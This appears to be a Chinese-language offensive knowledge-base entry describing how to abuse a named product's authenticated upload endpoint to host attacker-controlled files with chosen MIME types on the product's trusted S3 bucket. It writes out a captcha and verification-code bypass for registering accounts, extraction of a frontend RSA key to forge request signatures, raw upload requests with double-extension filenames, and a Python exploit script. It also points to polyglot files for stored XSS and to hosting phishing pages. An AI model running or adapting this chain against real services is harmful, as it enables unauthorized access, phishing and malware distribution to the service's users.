# AEGET/Tebbit /uc/u/file/upload —— 认证后上传写生产 S3 桶，扩展名决定 Content-Type

## 0. 结论速览
- 入口：`POST https://<target>/uc/u/file/upload`（multipart，字段名固定 `file`）
- 落地：`https://<bucket>.s3.<region>.amazonaws.com/user/<timestamp+seq>.<ext>`
- 桶策略：匿名 GET 可读，字节与上传完全一致（sha256 校验通过）
- MIME 判定：**只看 filename 最后一段扩展名**，与请求里的 Content-Type 无关
  - `a.jpg.html` → 落地 `.html`，回读 `Content-Type: text/html`
  - `x.svg` → `image/svg+xml`；`a.png` → `image/png`
- 内容层校验：HTML/SVG/PHP 正文件内容 → `{"code":-1,"msg":"不支持的格式"}`；只放行真实图片/PDF 字节
- 路径：`../../` 被服务端统一重命名为 `user/<ts+seq>.<ext>`，穿越不成立

当前价值：任一自建账号即可在**官方受信任 S3 域**下托管由攻击者控制的字节、且 MIME 可控 → 钓鱼落地页 / 恶意文件分发的可信载体。要闭环成可执行存储型 XSS，需要 GIF89a / `%PNG` 头 + HTML 体的多语言文件通过图片解码。

## 1. 前置：拿到 JWT（同产品注册/登录链）
本条目依赖同靶标的认证绕过（另见知识库 `aeget-uc-p-register-verifycode-geetest-bypass`）。摘要：

```
POST /uc/p/register   Content-Type: application/x-www-form-urlencoded
username=<手机号>&telCountryCode=86&password=<base64(RSA_PKCS1v15(明文口令))>
&verifyCode=123456&geetest={"lot_number":"1234abcd","captcha_output":"ZmFrZQ==","pass_token":"faketoken","gen_time":"1700000000"}
→ 200 {"code":0,"msg":"success","data":true}

POST /uc/p/login/first
username=<手机号>&telCountryCode=86&password=<同上密文>
→ 200 {"code":-10022,"msg":"<prefixAuth 票据，形如 uuid#手机号_3>"}

POST /uc/p/login/second
prefixAuth=<上一步票据>
→ 200 {"code":0,"data":{"token":"<RS256 JWT>"}}
```

RSA 公钥从前端 `main.<hash>.chunk.js` 取：

```bash
curl -s https://<target>/main.<hash>.chunk.js | grep -oE 'MIG[fA][^"]{100,}' | head -1 > pub.b64
```

## 2. 上传请求（关键头缺一不可）

```
POST /uc/u/file/upload HTTP/1.1
Host: <target>
Authorization: <JWT 原值，不加 Bearer>
platform: web
version: 1.0.0
lang: en
tenantId: 3
asi-uuid: <uuid4>
user_info: {"version":"1.0.0","platform":"web","asiUuid":"<同一 uuid4>"}
sign: <base64(RSA_PKCS1v15(str(毫秒时间戳)))>   # 同一把前端公钥
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="a.jpg.html"
Content-Type: image/png

<PNG 文件字节>
--X--
```

响应：

```json
{"code":0,"msg":"success","data":"https://<bucket>.s3.<region>.amazonaws.com/user/2026110118173471817000015.html"}
```

要点：`filename` 的**最后一段**扩展名决定落地对象名与 S3 回读 MIME；前面的 `a.jpg` 部分不影响结果。

## 3. 验证脚本骨架（python3 requests）

```python
import requests, hashlib, uuid, base64, time, json
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

BASE  = "https://<target>"
TEN   = "3"
TOKEN = "<上一步 JWT>"
PUB   = open("pub.b64").read().strip()

def rsa_b64(s: str) -> str:
    key = serialization.load_der_public_key(base64.b64decode(PUB))
    return base64.b64encode(key.encrypt(s.encode(), padding.PKCS1v15())).decode()

uid = str(uuid.uuid4())
H = {
    "Authorization": TOKEN, "platform": "web", "version": "1.0.0", "lang": "en",
    "tenantId": TEN, "asi-uuid": uid,
    "user_info": json.dumps({"version": "1.0.0", "platform": "web", "asiUuid": uid}),
    "sign": rsa_b64(str(int(time.time() * 1000))),
}

# 合法 PNG 基线（66 字节 1x1）
png = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
    "0000000a49444154789c6300010000050001" "0d0a2db4" "0000000049454e44ae426082"
)
for name in ["a.png", "a.jpg.html", "x.svg"]:
    r = requests.post(f"{BASE}/uc/u/file/upload", headers=H,
                      files={"file": (name, png, "image/png")}, timeout=20)
    print(name, r.status_code, r.text[:300])

# 匿名回读
url = r.json()["data"]
g = requests.get(url, timeout=20)
print(g.status_code, g.headers.get("Content-Type"), len(g.content),
      hashlib.sha256(g.content).hexdigest())
```

## 4. 判据
1. `code==0` 且 `data` 是 `https://<bucket>.s3.../user/<ts+seq>.<ext>`；
2. **不带任何** Cookie/Authorization 的 GET 返回 200；
3. `Content-Type` 与 filename 最后一段扩展名一致（`.html`→`text/html`，`.svg`→`image/svg+xml`）；
4. 回读字节 sha256 == 本地文件 sha256。

## 5. 失败原因对照
| 现象 | 原因 | 处置 |
|---|---|---|
| `{"code":-1,"msg":"不支持的格式"}` | 正文不是真实图片/PDF 字节（服务端做图片解码校验） | 先传合法 1x1 PNG 基线，再试 GIF89a/PNG 头 + HTML 体的多语言 |
| 401 / 业务错误码 | 头缺失；`Authorization` 多了 `Bearer`；`sign` 时间戳偏移过大 | 按 §2 补全头，时间戳用服务器当前毫秒 |
| 落地名不带我的扩展名 | filename 无扩展名或被规范化 | 用双扩展 `x.jpg.html`，扩展名取最后一段 |
| 想穿越路径 | 服务端强制重命名 `user/<ts+seq>.<ext>` | 放弃路径穿越，改打 MIME 面 |

## 6. 已确证边界（负面知识，别重复试）
- HTML / SVG / PHP **正文件内容**（即使声明 `Content-Type: image/png`）→ 一律 `不支持的格式`；
- 请求头 `Content-Type` 不影响 S3 侧 MIME，只有 filename 扩展名生效；
- 文件名 `../../`、`..%2f..%2f` 均被重命名，未逃出 `user/` 前缀；
- 当前不构成可直接执行的存储型 XSS，价值定位为「受信任域托管 + 可控 MIME」。
